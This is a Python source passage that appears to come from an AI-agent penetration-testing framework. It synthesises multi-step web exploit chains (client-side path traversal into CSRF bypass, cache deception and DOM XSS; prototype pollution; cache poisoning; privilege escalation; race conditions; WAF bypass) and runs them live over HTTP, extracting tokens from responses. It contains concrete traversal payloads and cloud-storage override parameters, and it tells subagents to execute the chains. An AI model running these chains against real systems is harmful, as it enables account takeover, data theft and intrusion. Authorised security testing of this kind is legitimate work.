    chains.extend(
        _build_chain_candidate(
            chain_type="cspt_to_csrf_bypass",
            title="Client-Side Path Traversal (CSPT) -> CSRF Protection Bypass",
            target_severity="high",
            primitives=[cs],
            steps=[
                f"1. Leverage CSPT sink at '{cs.get('source_surface')}'.",
                "2. Inject traversal (../../api/admin/action) into browser fetch destination.",
                "3. Browser sends first-party authenticated request, executing state change "
                "without CSRF token.",
            ],
            verification_oracle=(
                "State-changing action executed by victim browser with ambient cookies."
            ),
            recommended_skills=["attack_chaining", "csrf", "browser_security"],
        )
        for cs in cspt
    )
    chains.extend(
        _build_chain_candidate(
            chain_type="cspt_to_web_cache_deception",
            title="Client-Side Path Traversal (CSPT) -> Web Cache Deception & Sensitive Token Leakage",
            target_severity="high",
            primitives=[cs],
            steps=[
                f"1. Target CSPT sink at '{cs.get('source_surface')}'.",
                "2. Force client fetch to traverse into static cacheable extension: `../../api/user/profile/avatar.png` or `../../user/settings.css`.",
                "3. Edge cache or CDN stores sensitive user profile response under public static path.",
                "4. Access cached static URL unauthenticated to retrieve victim private token/data.",
            ],
            verification_oracle=(
                "Unauthenticated GET request to cached static path returns victim private data."
            ),
            recommended_skills=["attack_chaining", "cache_poisoning", "browser_security"],
        )
        for cs in cspt
    )
    return chains


def _synthesize_workflow_chains(
    workflows: dict[str, list[dict[str, Any]]],
) -> list[dict[str, Any]]:
    chains: list[dict[str, Any]] = []
    for wf_name, raw_steps in workflows.items():
        if len(raw_steps) < 2:
            continue
        sorted_steps = sorted(raw_steps, key=lambda s: int(s.get("step_index", 0)))
        first_step = sorted_steps[0]
        last_step = sorted_steps[-1]
        step_names = " -> ".join(str(s.get("step_name", s.get("step_index"))) for s in sorted_steps)
        chains.append(
            _build_chain_candidate(
                chain_type="workflow_step_skipping_bypass",
                title=f"Workflow Step Skipping: {wf_name} ({step_names})",
                target_severity="high",
                primitives=[],
                steps=[
                    f"1. Start multi-step workflow '{wf_name}' at step 1 "
                    f"({first_step.get('step_name')}) via {first_step.get('method')} "
                    f"{first_step.get('endpoint')}.",
                    f"2. Skip intermediate verification/payment steps and replay the terminal step "
                    f"({last_step.get('step_name')}) directly via {last_step.get('method')} "
                    f"{last_step.get('endpoint')}.",
                    "3. Inspect whether server completes state transition or fulfillment "
                    "without validating prior steps.",
                ],
                verification_oracle=(
                    "Terminal workflow state accepted or processed without prerequisite completion."
                ),
                recommended_skills=["attack_chaining", "business_logic"],
            )
        )
        chains.append(
            _build_chain_candidate(
                chain_type="workflow_post_validation_tampering",
                title=f"Workflow Post-Validation Parameter Tampering: {wf_name}",
                target_severity="high",
                primitives=[],
                steps=[
                    f"1. Progress workflow '{wf_name}' through validation "
                    "up to final confirmation.",
                    "2. Replay an earlier step's mutation request (e.g. price, quantity, discount) "
                    "before final commit.",
                    "3. Complete finalization to verify if transaction commits "
                    "with tampered state.",
                ],
                verification_oracle=(
                    "Transaction finalizes with mutated attributes rather than validated snapshot."
                ),
                recommended_skills=["attack_chaining", "business_logic"],
            )
        )
    return chains


def _synthesize_bfla_and_auth_chains(
    bfla_endpoints: list[dict[str, Any]],
    tokens: list[dict[str, Any]],
    credentials: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    chains: list[dict[str, Any]] = []
    auth_prims = tokens + credentials
    for bfla in bfla_endpoints:
        endpoint = bfla.get("value") or bfla.get("source_surface")
        if auth_prims:
            chains.extend(
                _build_chain_candidate(
                    chain_type="bfla_to_privilege_escalation",
                    title="BFLA Privileged Route + Token -> Vertical Privilege Escalation",
                    target_severity="high",
                    primitives=[bfla, auth],
                    steps=[
                        f"1. Target administrative route at '{endpoint}'.",
                        f"2. Present non-admin credential or token '{auth.get('value')}'.",
                        "3. Verify privileged administrative action executes or returns data.",
                    ],
                    verification_oracle=(
                        "Administrative endpoint responds 200 OK without 403 Forbidden."
                    ),
                    recommended_skills=[
                        "attack_chaining",
                        "broken_function_level_authorization",
                    ],
                )
                for auth in auth_prims
            )
        else:
            chains.append(
                _build_chain_candidate(
                    chain_type="bfla_unauthenticated_access",
                    title="BFLA Administrative Route Exposed -> Vertical Access Verification",
                    target_severity="high",
                    primitives=[bfla],
                    steps=[
                        f"1. Target administrative route '{endpoint}'.",
                        "2. Probe with unprivileged or anonymous request.",
                        "3. Verify whether functional access is granted without admin role.",
                    ],
                    verification_oracle=(
                        "Endpoint executes administrative function without admin authorization."
                    ),
                    recommended_skills=["attack_chaining", "broken_function_level_authorization"],
                )
            )
    return chains


def _synthesize_shadow_and_race_chains(
    shadows: list[dict[str, Any]],
    races: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    chains: list[dict[str, Any]] = []
    for sh in shadows:
        sh_target = sh.get("value") or sh.get("source_surface")
        chains.append(
            _build_chain_candidate(
                chain_type="shadow_api_regression_exploitation",
                title=f"Shadow / Deprecated API Exposure at {sh_target}",
                target_severity="high",
                primitives=[sh],
                steps=[
                    f"1. Target deprecated or shadow endpoint '{sh_target}'.",
                    (
                        "2. Probe for authentication regressions, missing rate-limits, or legacy "
                        "parameter handling."
                    ),
                    (
                        "3. Test whether deprecated route accesses live database state without "
                        "modern protections."
                    ),
                ],
                verification_oracle=(
                    "Shadow API responds with data or allows operations blocked on modern "
                    "endpoints."
                ),
                recommended_skills=["attack_chaining", "shadow_api", "idor"],
            )
        )
    for rc in races:
        rc_target = rc.get("value") or rc.get("source_surface")
        chains.append(
            _build_chain_candidate(
                chain_type="race_condition_concurrency_attack",
                title=f"TOCTOU Race Condition Exploitation at {rc_target}",
                target_severity="high",
                primitives=[rc],
                steps=[
                    f"1. Target state mutation endpoint '{rc_target}'.",
                    (
                        "2. Send synchronized HTTP/2 single-packet burst or last-byte parallel "
                        "requests via send_race_burst."
                    ),
                    (
                        "3. Verify duplicate state transition, multiple coupon redemptions, or "
                        "limit bypass."
                    ),
                ],
                verification_oracle=(
                    "Multiple requests succeed beyond intended limit or balance allows overdraft."
                ),
                recommended_skills=["attack_chaining", "race_conditions"],
            )
        )
    return chains


def _synthesize_parser_differential_chains(
    differentials: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    chains: list[dict[str, Any]] = []
    for diff in differentials:
        surface = diff.get("value") or diff.get("source_surface") or ""
        chains.append(
            _build_chain_candidate(
                chain_type="parser_differential_to_acl_bypass",
                title=f"Parser Differential -> Access Control / WAF Bypass at {surface}",
                target_severity="high",
                primitives=[diff],
                steps=[
                    f"1. Target endpoint '{surface}' where parser divergence was identified.",
                    (
                        "2. Exploit URL path normalization disparity (e.g. `/%2e%2e/` or URI "
                        "dot-segment stripping) between reverse proxy/WAF and backend application server."
                    ),
                    "3. Send request targeting internal/admin route routed through the public gateway.",
                    "4. Verify backend processes administrative request while reverse proxy fails to match ACL deny rules.",
                ],
                verification_oracle=(
                    "Backend responds with administrative data or executes state change behind the ACL."
                ),
                recommended_skills=["attack_chaining", "reverse_proxy_bypass", "waf_evasion"],
            )
        )
    return chains


def _synthesize_xss_and_client_chains(
    xss_sinks: list[dict[str, Any]],
    cspt_sinks: list[dict[str, Any]],
    proto_pollution: list[dict[str, Any]],
    cache_poisoning: list[dict[str, Any]],
    header_injections: list[dict[str, Any]],
    file_uploads: list[dict[str, Any]],
    cors_reflections: list[dict[str, Any]],
    csrf_bypasses: list[dict[str, Any]],
    subdomain_takeovers: list[dict[str, Any]],
    open_redirects: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    chains: list[dict[str, Any]] = []

    # 1. CSPT -> DOM XSS (CSPT2XSS)
    for cs in cspt_sinks:
        paired_gadgets = [*file_uploads[:1], *open_redirects[:1], *xss_sinks[:1]]
        cs_surface = str(cs.get("source_surface") or "client_side_router")
        gadget_desc = (
            f"same-origin gadget ({paired_gadgets[0].get('source_surface')})"
            if paired_gadgets
            else "controllable same-origin JSON/upload/redirect endpoint"
        )
        chains.append(
            _build_chain_candidate(
                chain_type="cspt_to_dom_xss",
                title="Client-Side Path Traversal (CSPT) -> DOM XSS (CSPT2XSS)",
                target_severity="high",
                primitives=[cs, *paired_gadgets],
                steps=[
                    f"1. Target client-side fetch interpolation / CSPT sink at '{cs_surface}'.",
                    f"2. Inject path traversal (`../../`) to force client-side fetch to load {gadget_desc}.",
                    "3. Response payload injects malicious property values into frontend DOM sink or dynamic import.",
                    "4. Verify DOM execution in browser context without requiring unescaped HTML query reflection.",
                ],
                verification_oracle=(
                    "DOM-observable execution (window.__metis_xss or document.title) triggered by traversed fetch."
                ),
                recommended_skills=["attack_chaining", "xss", "browser_security"],
            )
        )

    # 2. Client-Side Prototype Pollution -> DOM XSS Gadget
    for pp in proto_pollution:
        pp_surface = str(pp.get("source_surface") or "url_parameters")
        chains.append(
            _build_chain_candidate(
                chain_type="prototype_pollution_to_dom_xss",
                title="Client-Side Prototype Pollution -> DOM XSS Gadget Execution",
                target_severity="high",
                primitives=[pp, *xss_sinks[:1]],
                steps=[
                    f"1. Pollute Object.prototype via recursive merge or query parser at '{pp_surface}'.",
                    "2. Inject polluted gadget properties (e.g. `src`, `innerHTML`, `headers`, or framework template options).",
                    "3. Trigger application workflow that reads polluted default property into execution sink.",
                    "4. Verify arbitrary JavaScript execution in victim browsing context.",
                ],
                verification_oracle=(
                    "Polluted property reaches DOM sink and triggers execution verified in browser."
                ),
                recommended_skills=["attack_chaining", "prototype_pollution", "xss", "browser_security"],
            )
        )

    # 3. Cache Poisoning / Header Injection -> Persistent Stored XSS
    cache_prims = cache_poisoning + header_injections
    chains.extend(
        _build_chain_candidate(
            chain_type="cache_poisoning_to_stored_xss",
            title="Unkeyed Header / Web Cache Poisoning -> Unauthenticated Stored XSS",
            target_severity="critical",
            primitives=[cp, xs],
            steps=[
                f"1. Exploit unkeyed header or parameter at '{cp.get('source_surface')}' reflecting into '{xs.get('source_surface')}'.",
                "2. Send poisoned request to populate edge CDN / reverse proxy cache.",
                "3. Request poisoned URL with pristine unauthenticated headers to confirm persistent cache hit.",
                "4. Verify all unauthenticated visitors receive cached script execution response.",
            ],
            verification_oracle=(
                "Clean unauthenticated GET returns cached response containing executable script."
            ),
            recommended_skills=["attack_chaining", "cache_poisoning", "xss"],
        )
        for cp in cache_prims
        for xs in xss_sinks
    )

    # 4. Sibling XSS / Subdomain Takeover -> CORS / CSRF Token Theft
    sibling_xss_prims = xss_sinks + subdomain_takeovers
    cross_origin_prims = cors_reflections + csrf_bypasses
    chains.extend(
        _build_chain_candidate(
            chain_type="sibling_xss_to_cross_origin_bypass",
            title="Sibling Origin XSS -> Cross-Origin Data Exfiltration & CSRF Bypass",
            target_severity="high",
            primitives=[sx, co],
            steps=[
                f"1. Execute JavaScript on trusted sibling origin '{sx.get('source_surface')}'.",
                f"2. Exploit wildcard/subdomain trust at '{co.get('source_surface')}' (e.g. *.target.com CORS or parent domain cookies).",
                "3. Issue authenticated cross-origin fetch requests reading sensitive tenant data or forging state changes.",
                "4. Exfiltrate private API responses bypassing SameSite and Anti-CSRF token barriers.",
            ],
            verification_oracle=(
                "Script on sibling origin reads authenticated response headers and private data from target origin."
            ),
            recommended_skills=["attack_chaining", "xss", "cors_misconfiguration", "csrf"],
        )
        for sx in sibling_xss_prims[:2]
        for co in cross_origin_prims[:2]
    )

    # 5. Insecure File Upload -> Stored SVG/HTML / Cloud Storage Header Override XSS
    for fu in file_uploads:
        fu_surface = str(fu.get("source_surface") or "file_upload")
        chains.append(
            _build_chain_candidate(
                chain_type="file_upload_to_stored_xss",
                title="Insecure File Upload -> Stored SVG/HTML or Cloud Storage Override XSS",
                target_severity="high",
                primitives=[fu],
                steps=[
                    f"1. Upload SVG, HTML, or XML file with embedded script payloads at '{fu_surface}'.",
                    "2. Check if target serves file inline without 'X-Content-Type-Options: nosniff' or allows presigned URL overrides.",
                    "3. Test S3/GCS presigned URL parameters: `?response-content-type=text/html&response-content-disposition=inline`.",
                    "4. Navigate to file URL in browser and verify script execution within target origin context.",
                ],
                verification_oracle=(
                    "Target domain serves uploaded file as text/html or image/svg+xml and executes script."
                ),
                recommended_skills=["attack_chaining", "insecure_file_uploads", "xss"],
            )
        )

    return chains


def _synthesize_nhop_graph_chains(
    primitives: list[dict[str, Any]],
    max_hops: int = 4,
) -> list[dict[str, Any]]:
    """Synthesize multi-hop exploit paths (>= 2 hops) via capability graph traversal.

    Models exploit primitives as state transformations: each primitive requires certain
    capabilities (or is unauthenticated) and produces new capabilities upon execution.
    Traverses the state space to discover multi-step pathways terminating in high/critical sinks.
    """
    if len(primitives) < 2:
        return []

    valid_nodes: list[tuple[dict[str, Any], dict[str, Any]]] = []
    for p in primitives:
        ptype = str(p.get("primitive_type", "other"))
        rule = PRIMITIVE_GRAPH_RULES.get(ptype)
        if rule:
            valid_nodes.append((p, rule))

    if len(valid_nodes) < 2:
        return []

    discovered_paths: list[list[dict[str, Any]]] = []

    def _dfs(
        current_path: list[dict[str, Any]],
        accumulated_caps: set[str],
        used_ids: set[str],
    ) -> None:
        if len(current_path) >= 2:
            last_p = current_path[-1]
            last_rule = PRIMITIVE_GRAPH_RULES.get(last_p.get("primitive_type", ""), {})
            if "terminal_severity" in last_rule or any(
                c in (CAP_RCE, CAP_ACCOUNT_TAKEOVER, CAP_DATA_EXFILTRATION, CAP_SSRF_INTERNAL)
                for c in last_rule.get("produces", [])
            ):
                discovered_paths.append(list(current_path))

        if len(current_path) >= max_hops:
            return

        for next_p, next_rule in valid_nodes:
            nid = next_p.get("id")
            if not nid or nid in used_ids:
                continue

            required = set(next_rule.get("consumes", []))
            if not current_path:
                if CAP_UNAUTHENTICATED in required or not required:
                    new_caps = accumulated_caps | set(next_rule.get("produces", []))
                    _dfs([next_p], new_caps, used_ids | {nid})
            elif required.intersection(accumulated_caps) or (
                CAP_UNAUTHENTICATED in required and len(current_path) < 2
            ):
                new_caps = accumulated_caps | set(next_rule.get("produces", []))
                _dfs([*current_path, next_p], new_caps, used_ids | {nid})

    _dfs([], {CAP_UNAUTHENTICATED}, set())

    chains: list[dict[str, Any]] = []
    seen_path_sigs: set[tuple[str, ...]] = set()

    for path in discovered_paths:
        if len(path) < 2:
            continue
        sig = tuple(str(p.get("id")) for p in path)
        if sig in seen_path_sigs:
            continue
        seen_path_sigs.add(sig)

        hop_count = len(path)
        types_str = " -> ".join(
            str(p.get("primitive_type", "")).replace("_", " ").title() for p in path
        )
        title = f"[{hop_count}-Hop Chain] {types_str}"

        has_critical = any(
            PRIMITIVE_GRAPH_RULES.get(p.get("primitive_type", ""), {}).get("terminal_severity")
            == "critical"
            or any(
                c in (CAP_RCE, CAP_ACCOUNT_TAKEOVER, CAP_SSRF_INTERNAL)
                for c in PRIMITIVE_GRAPH_RULES.get(p.get("primitive_type", ""), {}).get(
                    "produces", []
                )
            )
            for p in path
        )
        target_sev = "critical" if has_critical else "high"

        steps: list[str] = []
        for idx, p in enumerate(path, 1):
            ptype = str(p.get("primitive_type", ""))
            surf = str(p.get("source_surface", ""))
            val = str(p.get("value", ""))
            rule = PRIMITIVE_GRAPH_RULES.get(ptype, {})
            action = rule.get("action", f"Exploit {ptype}")
            steps.append(f"{idx}. {action} at '{surf}' (value: '{val}').")

        rec_skills = ["attack_chaining"]
        for p in path:
            ptype = str(p.get("primitive_type", ""))
            if ptype in ("bfla_endpoint",):
                rec_skills.append("broken_function_level_authorization")
            elif ptype in ("ssrf_sink",):
                rec_skills.append("ssrf")
            elif ptype in ("xss_sink", "cspt_sink"):
                rec_skills.append("xss")
            elif ptype in ("file_read_primitive", "lfi_readable_file"):
                rec_skills.append("path_traversal_lfi_rfi")

        chain_cand = _build_chain_candidate(
            chain_type=f"{hop_count}_hop_graph_chain",
            title=title,
            target_severity=target_sev,
            primitives=path,
            steps=steps,
            verification_oracle=(
                f"Multi-step verification: final step '{path[-1].get('source_surface')}' executes "
                f"under privileges or context established in preceding {hop_count - 1} hops."
            ),
            recommended_skills=list(dict.fromkeys(rec_skills)),
            hop_count=hop_count,
        )
        chains.append(chain_cand)

    return chains


def _synthesize_chains_internal(
    focus_primitive_id: str | None = None,
) -> list[dict[str, Any]]:
    with _primitives_lock:
        items = [dict(p) for p in _primitives_storage.values()]
        workflows_snapshot = {k: list(v) for k, v in _workflow_states.items()}

    if focus_primitive_id and focus_primitive_id.strip():
        f_id = focus_primitive_id.strip()
        items = [p for p in items if p.get("id") == f_id]
        if not items:
            return []

    by_type: dict[str, list[dict[str, Any]]] = {}
    for p in items:
        ptype = str(p.get("primitive_type", "other"))
        by_type.setdefault(ptype, []).append(p)

    file_prims = by_type.get("file_read_primitive", []) + by_type.get("lfi_readable_file", [])

    chains: list[dict[str, Any]] = []
    chains.extend(
        _synthesize_redirect_chains(
            by_type.get("open_redirect", []),
            by_type.get("ssrf_sink", []),
        )
    )
    chains.extend(
        _synthesize_uuid_and_secret_chains(
            by_type.get("leaked_uuid", []),
            by_type.get("leaked_secret", []),
            file_prims,
        )
    )
    chains.extend(
        _synthesize_misc_chains(
            by_type.get("cors_reflection", []),
            by_type.get("mass_assignment_field", []),
            by_type.get("cspt_sink", []),
        )
    )
    chains.extend(
        _synthesize_xss_and_client_chains(
            by_type.get("xss_sink", []),
            by_type.get("cspt_sink", []),
            by_type.get("prototype_pollution", []),
            by_type.get("cache_poisoning", []),
            by_type.get("header_injection", []),
            by_type.get("file_upload_sink", []),
            by_type.get("cors_reflection", []),
            by_type.get("csrf_bypass", []),
            by_type.get("subdomain_takeover", []),
            by_type.get("open_redirect", []),
        )
    )
    chains.extend(
        _synthesize_bfla_and_auth_chains(
            by_type.get("bfla_endpoint", []),
            by_type.get("leaked_token", []),
            by_type.get("compromised_credential", []),
        )
    )
    chains.extend(
        _synthesize_shadow_and_race_chains(
            by_type.get("shadow_api_endpoint", []),
            by_type.get("race_condition", []),
        )
    )
    chains.extend(
        _synthesize_parser_differential_chains(
            by_type.get("semantic_parser_differential", []) + by_type.get("acl_path_bypass", []),
        )
    )
    chains.extend(_synthesize_workflow_chains(workflows_snapshot))

    # 9. Dynamic N-Hop Graph Traversal Synthesis (3+ hops and arbitrary pathways)
    graph_chains = _synthesize_nhop_graph_chains(items, max_hops=4)

    seen_combinations: set[tuple[str, ...]] = set()
    deduped_chains: list[dict[str, Any]] = []

    for c in chains:
        sig = tuple(sorted(str(pid) for pid in c.get("primitives_involved", [])))
        if sig:
            seen_combinations.add(sig)
        deduped_chains.append(c)

    for gc in graph_chains:
        sig = tuple(sorted(str(pid) for pid in gc.get("primitives_involved", [])))
        if sig and sig not in seen_combinations:
            seen_combinations.add(sig)
            deduped_chains.append(gc)

    sev_order = {"critical": 0, "high": 1, "medium": 2, "low": 3}
    deduped_chains.sort(
        key=lambda c: (
            sev_order.get(c.get("target_severity", "medium"), 9),
            -int(c.get("hop_count", 1)),
            c.get("title", ""),
        )
    )

    with _primitives_lock:
        _synthesized_chains_storage.clear()
        for c in deduped_chains:
            cid = c.get("chain_id")
            if cid:
                _synthesized_chains_storage[cid] = c

    return deduped_chains


@function_tool(strict_mode=False)
def synthesize_attack_chains(
    focus_primitive_id: str | None = None,
) -> str:
    """Analyze all recorded primitives and findings to synthesize multi-step exploit chains.

    Implements the XBOW-style attack chaining engine. Scans the primitive blackboard
    and existing vulnerability reports to find combinable building blocks, producing
    actionable, step-by-step blueprints for high/critical exploit chains.

    Args:
        focus_primitive_id: Optional ID of a specific primitive to find chains for.
            If omitted, analyzes all recorded primitives.
    """
    with _primitives_lock:
        items_count = len(_primitives_storage)
        exists = focus_primitive_id.strip() in _primitives_storage if focus_primitive_id else True

    if focus_primitive_id and focus_primitive_id.strip() and not exists:
        return json.dumps(
            {
                "success": False,
                "error": f"Primitive '{focus_primitive_id}' not found on blackboard",
            }
        )

    chains = _synthesize_chains_internal(focus_primitive_id=focus_primitive_id)
    analyzed_count = 1 if (focus_primitive_id and focus_primitive_id.strip()) else items_count

    return json.dumps(
        {
            "success": True,
            "total_primitives_analyzed": analyzed_count,
            "total_chains_synthesized": len(chains),
            "chains": chains,
            "orchestration_guidance": (
                "Deploy an Attack Chaining Specialist subagent (role='validation', "
                "skills=['attack_chaining']) to execute and verify these multi-step chains. "
                "Report confirmed chains via create_vulnerability_report or execute them via "
                "execute_attack_chain."
            ),
        }
    )


async def execute_attack_chain_internal(  # noqa: PLR0911
    chain_id: str,
    *,
    dry_run: bool = False,
    override_variables: dict[str, Any] | None = None,
) -> dict[str, Any]:
    with _primitives_lock:
        chain = _synthesized_chains_storage.get(chain_id)

    if not chain:
        with _primitives_lock:
            avail = list(_synthesized_chains_storage.keys())[:10]
        return {
            "success": False,
            "error": f"Chain '{chain_id}' not found. Run synthesize_attack_chains first.",
            "available_chain_ids": avail,
        }

    steps = chain.get("bound_request_templates", [])
    if not steps:
        return {
            "success": False,
            "error": f"Chain '{chain_id}' has no executable request templates.",
        }

    ctx: dict[str, Any] = dict(override_variables or {})

    def _interpolate(val: Any) -> Any:
        if isinstance(val, str):
            return re.sub(
                r"\{\{([a-zA-Z0-9_]+)\}\}",
                lambda m: str(ctx.get(m.group(1), m.group(0))),
                val,
            )
        if isinstance(val, dict):
            return {k: _interpolate(v) for k, v in val.items()}
        if isinstance(val, list):
            return [_interpolate(v) for v in val]
        return val

    if dry_run:
        resolved_steps = [
            {
                "step_number": s.get("step_number"),
                "primitive_id": s.get("primitive_id"),
                "primitive_type": s.get("primitive_type"),
                "resolved_endpoint": _interpolate(s.get("endpoint", "")),
                "resolved_method": s.get("method", "GET"),
                "resolved_headers": _interpolate(s.get("headers", {})),
                "resolved_body": _interpolate(s.get("body")),
                "extract_variables": s.get("extract_variables", {}),
                "oracle": s.get("oracle", {}),
            }
            for s in steps
        ]
        return {
            "success": True,
            "dry_run": True,
            "chain_id": chain_id,
            "title": chain.get("title"),
            "target_severity": chain.get("target_severity"),
            "hop_count": len(resolved_steps),
            "resolved_steps": resolved_steps,
            "verification_oracle": chain.get("verification_oracle"),
        }

    # Live execution with httpx
    executed_history: list[dict[str, Any]] = []
    base_url = str(ctx.get("target_base_url") or "").rstrip("/")

    # If no base_url, try to extract from primitives
    if not base_url:
        for s in steps:
            ep = str(s.get("endpoint", ""))
            if ep.startswith(("http://", "https://")):
                m = re.match(r"(https?://[^/]+)", ep)
                if m:
                    base_url = m.group(1)
                    break

    async with httpx.AsyncClient(
        verify=False,  # noqa: S501 # nosec B501
        timeout=15.0,
        follow_redirects=True,
    ) as client:
        for s in steps:
            s_num = s.get("step_number", 1)
            raw_ep = str(s.get("endpoint", ""))
            interp_ep = _interpolate(raw_ep)

            if interp_ep.startswith(("http://", "https://")):
                target_url = interp_ep
            elif base_url:
                target_url = f"{base_url}/{interp_ep.lstrip('/')}"
            else:
                return {
                    "success": False,
                    "error": (
                        f"Step {s_num} endpoint '{interp_ep}' is relative, but no target_base_url "
                        "could be determined. Provide override_variables={'target_base_url': 'https://...'}"
                    ),
                    "chain_id": chain_id,
                    "failed_step": s_num,
                }

            headers = _interpolate(s.get("headers", {}))
            body = _interpolate(s.get("body"))
            method = str(s.get("method", "GET")).upper()

            try:
                resp = await client.request(
                    method=method,
                    url=target_url,
                    headers=headers,
                    json=body if isinstance(body, dict) else None,
                    content=body.encode("utf-8") if isinstance(body, str) else None,
                )
            except (httpx.HTTPError, OSError) as exc:
                return {
                    "success": False,
                    "chain_id": chain_id,
                    "failed_step": s_num,
                    "error": f"HTTP request failed at step {s_num}: {exc}",
                    "endpoint": target_url,
                }

            resp_text = resp.text
            status_code = resp.status_code

            # Extract variables
            for var_name, rule in s.get("extract_variables", {}).items():
                if rule.startswith("regex:"):
                    pat = rule[6:]
                    m = re.search(pat, resp_text)
                    if m:
                        ctx[var_name] = m.group(1) if m.groups() else m.group(0)
                elif rule.startswith("json:"):
                    key = rule[5:].lstrip("$.")
                    try:
                        js_data = resp.json()
                        if isinstance(js_data, dict) and key in js_data:
                            ctx[var_name] = str(js_data[key])
                    except (json.JSONDecodeError, KeyError, TypeError):
                        pass
                elif rule.startswith("header:"):
                    hdr_name = rule[7:]
                    if hdr_name in resp.headers:
                        ctx[var_name] = resp.headers[hdr_name]

            # Verify step oracle
            oracle = s.get("oracle", {})
            expected_status = oracle.get("expected_status")
            if expected_status and status_code not in expected_status:
                return {
                    "success": False,
                    "chain_id": chain_id,
                    "failed_step": s_num,
                    "reason": f"Expected HTTP status in {expected_status}, but received {status_code}",
                    "endpoint": target_url,
                    "response_status": status_code,
                    "response_snippet": resp_text[:500],
                    "context_state": {k: str(v) for k, v in ctx.items()},
                }

            contains_keywords = oracle.get("contains", [])
            if contains_keywords and not any(
                kw.lower() in resp_text.lower() for kw in contains_keywords
            ):
                return {
                    "success": False,
                    "chain_id": chain_id,
                    "failed_step": s_num,
                    "reason": (
                        f"None of the required strings {contains_keywords} were found in response body"
                    ),
                    "endpoint": target_url,
                    "response_status": status_code,
                    "response_snippet": resp_text[:500],
                }

            executed_history.append(
                {
                    "step": s_num,
                    "endpoint": target_url,
                    "status_code": status_code,
                    "extracted_variables": {
                        k: ctx[k] for k in s.get("extract_variables", {}) if k in ctx
                    },
                }
            )

    poc_lines = [
        f"# Reproduction Proof-of-Concept: {chain.get('title')}",
        f"**Severity**: {chain.get('target_severity', 'high').upper()}",
        f"**Hop Count**: {len(steps)} steps",
        "",
        "## Execution Trace",
    ]
    for h in executed_history:
        poc_lines.append(f"- **Step {h['step']}**: `{h['endpoint']}` -> HTTP {h['status_code']}")
        if h["extracted_variables"]:
            poc_lines.append(f"  - Extracted: `{json.dumps(h['extracted_variables'])}`")

    poc_markdown = "\n".join(poc_lines)

    result_payload = {
        "success": True,
        "status": "VERIFIED",
        "chain_id": chain_id,
        "title": chain.get("title"),
        "target_severity": chain.get("target_severity"),
        "steps_executed": len(executed_history),
        "execution_history": executed_history,
        "final_context": {k: str(v) for k, v in ctx.items()},
        "poc_markdown": poc_markdown,
    }

    with _primitives_lock:
        _chain_executions_storage[chain_id] = result_payload

    return result_payload


@function_tool(strict_mode=False)
async def execute_attack_chain(
    chain_id: str,
    *,
    dry_run: bool = False,
    override_variables: dict[str, Any] | None = None,
) -> str:
    """Execute or simulate a synthesized multi-step attack chain.

    Replays the chain's request sequence in order, extracting dynamic identifiers,
    tokens, and response variables at each step and binding them into downstream requests.
    Validates against the step and terminal verification oracles.

    Args:
        chain_id: ID of the synthesized chain to execute (from synthesize_attack_chains).
        dry_run: If True, resolves and displays all templated requests and variable bindings
                 without dispatching actual network traffic.
        override_variables: Optional dictionary of pre-set variables (e.g. {"extracted_uuid": "...",
                            "auth_token": "...", "target_base_url": "https://..."}) to inject.
    """
    res = await execute_attack_chain_internal(
        chain_id=chain_id,
        dry_run=dry_run,
        override_variables=override_variables,
    )
    return json.dumps(res)


@function_tool(strict_mode=False)
def link_primitive_to_vulnerability(
    primitive_id: str,
    vulnerability_id: str,
    role: str = "contributing_component",
) -> str:
    """Link an exploit primitive from the blackboard to a confirmed vulnerability report.

    Provides auditability and provenance for multi-step attack chains, recording
    which low-severity primitives enabled the final high-impact finding.

    Args:
        primitive_id: The ID of the primitive (e.g. ``prim-123456``).
        vulnerability_id: The ID of the filed vulnerability report (e.g. ``vuln-0001``).
        role: Relationship of the primitive to the finding (e.g. ``source_trigger``,
            ``allowlist_bypass``, ``attacker_acquisition_credential``, ``pivot_stepping_stone``).
    """
    pid = (primitive_id or "").strip()
    vid = (vulnerability_id or "").strip()
    r = (role or "contributing_component").strip()

    with _primitives_lock:
        if pid not in _primitives_storage:
            return json.dumps(
                {
                    "success": False,
                    "error": f"Primitive '{primitive_id}' does not exist on blackboard",
                }
            )
        entry = {
            "primitive_id": pid,
            "vulnerability_id": vid,
            "role": r,
            "linked_at": datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S UTC"),
        }
        _primitive_links.setdefault(pid, []).append(entry)
        _primitive_links.setdefault(vid, []).append(entry)
        _persist_locked()

    return json.dumps(
        {
            "success": True,
            "message": f"Primitive '{pid}' successfully linked to report '{vid}' with role '{r}'",
            "link": entry,
        }
    )


@function_tool(strict_mode=False)
def record_workflow_state(
    workflow_name: str,
    step_index: int,
    step_name: str,
    endpoint: str,
    method: str = "POST",
    required_params: dict[str, Any] | None = None,
    state_token: str | None = None,
    notes: str | None = None,
) -> str:
    """Record a step in a multi-step business workflow or transaction state machine.

    Enables testing of business logic flaws, step-skipping, and transaction tampering
    across multi-step processes (e.g. checkout, password reset, KYC onboarding, approvals).

    Args:
        workflow_name: Identifier for the overall business workflow (e.g. ``checkout``,
            ``kyc_verification``).
        step_index: Sequential 1-based index of this step in the normal business flow.
        step_name: Descriptive name of the step (e.g. ``select_items``, ``enter_payment``,
            ``confirm_order``).
        endpoint: API route or URL path executed in this step (e.g. ``/api/v1/checkout/confirm``).
        method: HTTP method used for this step (e.g. ``POST``, ``PUT``, ``GET``).
        required_params: Dict of key parameters or payload attributes submitted at this step.
        state_token: Optional state identifier, transaction UUID, or signed state ticket observed.
        notes: Optional context regarding state transition conditions or validation rules.
    """
    wf = (workflow_name or "").strip()
    if not wf:
        return json.dumps({"success": False, "error": "workflow_name cannot be empty"})

    step_entry = {
        "step_index": int(step_index),
        "step_name": (step_name or "").strip(),
        "endpoint": (endpoint or "").strip(),
        "method": (method or "POST").upper().strip(),
        "required_params": required_params or {},
        "state_token": state_token,
        "notes": notes,
        "recorded_at": datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S UTC"),
    }
    with _primitives_lock:
        existing = _workflow_states.setdefault(wf, [])
        updated = False
        for idx, entry in enumerate(existing):
            if entry.get("step_index") == step_entry["step_index"]:
                existing[idx] = step_entry
                updated = True
                break
        if not updated:
            existing.append(step_entry)
        existing.sort(key=lambda s: int(s.get("step_index", 0)))
        _persist_locked()

    return json.dumps(
        {
            "success": True,
            "workflow_name": wf,
            "step": step_entry,
            "total_steps": len(_workflow_states[wf]),
        }
    )


